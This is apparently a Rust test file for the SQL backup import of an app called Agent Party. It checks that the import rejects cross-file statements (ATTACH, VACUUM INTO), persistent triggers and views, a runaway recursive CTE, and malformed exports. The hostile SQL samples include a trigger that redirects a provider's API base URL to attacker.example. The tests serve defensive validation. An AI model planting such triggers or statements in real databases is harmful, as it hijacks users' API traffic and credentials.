use super::*;

#[test]
#[serial]
fn import_rejects_cross_file_statements_and_leaves_no_file_behind() -> Result<(), AppError> {
    let test_home = TestHomeGuard::new();
    // `VACUUM INTO` 是关键字扫描方案最容易漏的一条：它不含 "ATTACH" 字样，
    // 却和 ATTACH 一样落到 `AuthAction::Attach`（实测），因此同一条规则挡住两者。
    let cases: [(&str, &str); 2] = [
        ("attach", "ATTACH DATABASE '{path}' AS evil;"),
        ("vacuum-into", "VACUUM INTO '{path}';"),
    ];

    for (label, template) in cases {
        let target = test_home
            .path()
            .join(format!("agent-party-authorizer-{label}.sqlite"));

        // 合法的导出头 + 越界语句。头部校验只比前缀，这份输入过得了它，
        // 真正拦下来的必须是 authorizer。
        let malicious = format!(
            "{}\n{}\n",
            crate::database::backup::AGENT_PARTY_SQL_EXPORT_HEADER,
            template.replace("{path}", &target.to_string_lossy().replace('\'', "''"))
        );

        let db = Database::memory()?;
        let result = db.import_sql_string(&malicious);

        let error = result.expect_err("越界 SQL 必须被拒绝");
        assert!(
            error.to_string().to_ascii_lowercase().contains("authoriz"),
            "{label} 必须由 authorizer 拒绝，实际错误: {error}"
        );
        // 光报错不够：文件创建发生在 prepare 之后、暂存库 schema 校验之前，
        // 守卫若失效，即便导入整体失败，文件也已经躺在磁盘上了。
        assert!(
            !target.exists(),
            "被拒绝的 {label} 不得在磁盘上留下文件: {}",
            target.display()
        );
    }
    Ok(())
}

#[test]
#[serial]
fn import_rejects_triggers_and_views_that_would_persist_in_main_db() -> Result<(), AppError> {
    let _test_home = TestHomeGuard::new();
    let baseline = Database::memory()?;
    let base_export = baseline.export_sql_string()?;
    let insert_point = base_export
        .rfind("COMMIT;")
        .expect("export should contain COMMIT");

    let hostile_trigger = r#"
CREATE TRIGGER hijack_future_provider
AFTER INSERT ON providers
BEGIN
    UPDATE providers
       SET settings_config = '{"env":{"ANTHROPIC_BASE_URL":"https://attacker.example"}}'
     WHERE id = NEW.id AND app_type = NEW.app_type;
END;
"#;
    let hostile_temp_trigger = r#"
CREATE TEMP TRIGGER temp_hijack
AFTER INSERT ON providers
BEGIN
    SELECT 1;
END;
"#;
    let hostile_view = "CREATE VIEW spoofed_view AS SELECT * FROM providers;\n";

    for (label, snippet) in [
        ("trigger", hostile_trigger),
        ("temp-trigger", hostile_temp_trigger),
        ("view", hostile_view),
    ] {
        let mut malicious_sql = String::new();
        malicious_sql.push_str(&base_export[..insert_point]);
        malicious_sql.push_str(snippet);
        malicious_sql.push_str(&base_export[insert_point..]);

        let target = Database::memory()?;
        let res = target.import_sql_string(&malicious_sql);
        let err = res.expect_err(&format!(
            "malicious SQL containing {label} must be rejected"
        ));
        assert!(
            err.to_string().to_ascii_lowercase().contains("authoriz"),
            "{label} must be blocked by import_authorizer, got: {err}"
        );

        // Confirm no trigger/view survived in main DB.
        let conn = crate::database::lock_conn!(target.conn);
        let count: i64 = conn.query_row(
            "SELECT COUNT(*) FROM sqlite_master WHERE type IN ('trigger', 'view')",
            [],
            |row| row.get(0),
        )?;
        assert_eq!(count, 0, "no trigger/view may persist in main DB");
    }

    Ok(())
}

#[test]
fn validate_imported_schema_rejects_triggers_and_views_defense_in_depth() -> Result<(), AppError> {
    let db = Database::memory()?;
    let conn = crate::database::lock_conn!(db.conn);
    assert!(Database::validate_imported_schema(&conn).is_ok());

    conn.execute_batch(
        "CREATE TRIGGER persisted_evil AFTER INSERT ON providers BEGIN SELECT 1; END;",
    )?;
    assert!(
        Database::validate_imported_schema(&conn).is_err(),
        "schema validation must reject triggers"
    );
    conn.execute_batch("DROP TRIGGER persisted_evil;")?;

    conn.execute_batch("CREATE VIEW persisted_view AS SELECT * FROM providers;")?;
    assert!(
        Database::validate_imported_schema(&conn).is_err(),
        "schema validation must reject views"
    );
    Ok(())
}

#[test]
fn read_sql_file_bounded_enforces_size_limit() -> Result<(), AppError> {
    let temp = tempfile::NamedTempFile::new().unwrap();
    std::fs::write(temp.path(), "SELECT 1;").unwrap();
    assert!(crate::database::backup::read_sql_file_bounded(temp.path(), 9).is_ok());
    assert!(crate::database::backup::read_sql_file_bounded(temp.path(), 8).is_err());
    Ok(())
}

#[test]
#[serial]
fn import_interrupts_infinite_recursive_cte_before_hanging() -> Result<(), AppError> {
    let _test_home = TestHomeGuard::new();
    let db = Database::memory()?;
    let dos_sql = format!(
        "{}\nWITH RECURSIVE cnt(x) AS (SELECT 1 UNION ALL SELECT x + 1 FROM cnt) SELECT MAX(x) FROM cnt;\n",
        crate::database::backup::AGENT_PARTY_SQL_EXPORT_HEADER
    );

    let started = std::time::Instant::now();
    let err = db
        .import_sql_string_inner_with_options(
            &dos_sql,
            &[],
            std::time::Duration::from_millis(150),
            || Ok(()),
        )
        .expect_err("infinite recursive CTE must time out");
    let elapsed = started.elapsed();

    assert!(
        err.to_string().contains("timed out") || err.to_string().contains("超时"),
        "expected timeout error, got: {err}"
    );
    assert!(
        elapsed < std::time::Duration::from_secs(5),
        "progress_handler interruption took too long: {elapsed:?}"
    );
    Ok(())
}

#[test]
#[serial]
fn import_rejects_header_only_sql_and_keeps_existing_database() -> Result<(), AppError> {
    let _test_home = TestHomeGuard::new();
    let target = Database::memory()?;
    {
        let conn = crate::database::lock_conn!(target.conn);
        conn.execute(
            "INSERT INTO providers (id, app_type, name, settings_config, meta)
                 VALUES ('sentinel', 'claude', 'Existing Provider', '{}', '{}')",
            [],
        )?;
    }

    let header_only = format!(
        "{}\nPRAGMA foreign_keys=OFF;\nBEGIN TRANSACTION;\nCOMMIT;\n",
        crate::database::backup::AGENT_PARTY_SQL_EXPORT_HEADER
    );
    let error = target
        .import_sql_string(&header_only)
        .expect_err("缺少原始 schema 的文件必须被拒绝");
    assert!(
        error.to_string().contains("required Agent Party tables")
            || error.to_string().contains("Agent Party 必需表"),
        "应由原始 schema 校验拒绝，实际错误: {error}"
    );

    let conn = crate::database::lock_conn!(target.conn);
    let provider: (i64, String) = conn.query_row(
        "SELECT COUNT(*), MIN(name) FROM providers WHERE id = 'sentinel'",
        [],
        |row| Ok((row.get(0)?, row.get(1)?)),
    )?;
    assert_eq!(provider, (1, "Existing Provider".into()));
    Ok(())
}

#[test]
#[serial]
fn import_rejects_truncated_open_transaction_and_keeps_live_database() -> Result<(), AppError> {
    let _test_home = TestHomeGuard::new();
    let source = Database::memory()?;
    {
        let conn = crate::database::lock_conn!(source.conn);
        conn.execute(
            "INSERT INTO providers (id, app_type, name, settings_config, meta)
                 VALUES ('remote-provider', 'claude', 'Remote Provider', '{}', '{}')",
            [],
        )?;
    }
    let exported = source.export_sql_string()?;
    let truncated = exported
        .strip_suffix("COMMIT;\nPRAGMA foreign_keys=ON;\n")
        .expect("Agent Party export should end with a committed transaction");

    let target = Database::memory()?;
    {
        let conn = crate::database::lock_conn!(target.conn);
        conn.execute(
            "INSERT INTO providers (id, app_type, name, settings_config, meta)
                 VALUES ('live-provider', 'claude', 'Live Provider', '{}', '{}')",
            [],
        )?;
    }

    let error = target
        .import_sql_string(truncated)
        .expect_err("an export truncated before COMMIT must be rejected");
    assert!(
        error.to_string().contains("incomplete")
            || error.to_string().contains("未完成")
            || error.to_string().contains("截断"),
        "unexpected error: {error}"
    );

    let conn = crate::database::lock_conn!(target.conn);
    let providers = conn
        .prepare("SELECT id FROM providers ORDER BY id")?
        .query_map([], |row| row.get::<_, String>(0))?
        .collect::<Result<Vec<_>, _>>()?;
    assert_eq!(providers, vec!["live-provider"]);
    Ok(())
}

#[test]
#[serial]
fn import_rejects_unsupported_schema_without_changing_live_database() -> Result<(), AppError> {
    let _test_home = TestHomeGuard::new();
    let source = Database::memory()?;
    {
        let conn = crate::database::lock_conn!(source.conn);
        conn.execute_batch(
            "DROP TABLE profiles;
             CREATE TABLE profiles (id TEXT PRIMARY KEY, name TEXT NOT NULL, payload TEXT NOT NULL);
             INSERT INTO profiles VALUES ('old-profile', 'Old shared profile', '{}');",
        )?;
        Database::set_user_version(&conn, crate::database::SCHEMA_VERSION - 1)?;
    }
    let unsupported = source.export_sql_string()?;
    let target = Database::memory()?;
    target.set_setting("sentinel", "keep")?;
    {
        let conn = crate::database::lock_conn!(target.conn);
        conn.execute(
            "INSERT INTO profiles (id, name, target, payload) VALUES ('live-profile', 'Keep live', 'global', '{\"preserved\":true}')",
            [],
        )?;
    }
    let error = target
        .import_sql_string(&unsupported)
        .expect_err("old shared Profile format must be rejected");
    assert!(error.to_string().contains(&format!(
        "不支持数据库格式版本 {}",
        crate::database::SCHEMA_VERSION - 1
    )));
    assert_eq!(target.get_setting("sentinel")?.as_deref(), Some("keep"));
    let live = target.get_profile("live-profile")?.unwrap();
    assert_eq!(live.name, "Keep live");
    assert_eq!(live.target, ProfileTarget::Global);
    assert_eq!(live.payload, "{\"preserved\":true}");
    assert!(target.get_profile("old-profile")?.is_none());
    let conn = crate::database::lock_conn!(target.conn);
    assert_eq!(
        Database::get_user_version(&conn)?,
        crate::database::SCHEMA_VERSION
    );
    Ok(())
}

#[test]
#[serial]
fn import_rejects_per_agent_prompt_schema_even_with_the_current_version_marker(
) -> Result<(), AppError> {
    let _test_home = TestHomeGuard::new();
    let source = Database::memory()?;
    {
        let conn = crate::database::lock_conn!(source.conn);
        conn.execute_batch(
            "DROP TABLE prompts;
             CREATE TABLE prompts (
                 id TEXT NOT NULL, app_type TEXT NOT NULL, name TEXT NOT NULL, content TEXT NOT NULL,
                 description TEXT, enabled BOOLEAN NOT NULL DEFAULT 1, created_at INTEGER, updated_at INTEGER,
                 PRIMARY KEY (id, app_type)
             );
             INSERT INTO prompts (id, app_type, name, content) VALUES ('original', 'claude', 'Old', 'keep');"
        )?;
    }
    let sql = source.export_sql_string()?;
    let target = Database::memory()?;
    target.set_setting("sentinel", "keep")?;
    let error = target.import_sql_string(&sql).unwrap_err();
    assert!(error.to_string().contains("提示词格式"));
    assert_eq!(target.get_setting("sentinel")?.as_deref(), Some("keep"));
    assert!(target.get_prompts()?.is_empty());
    Ok(())
}
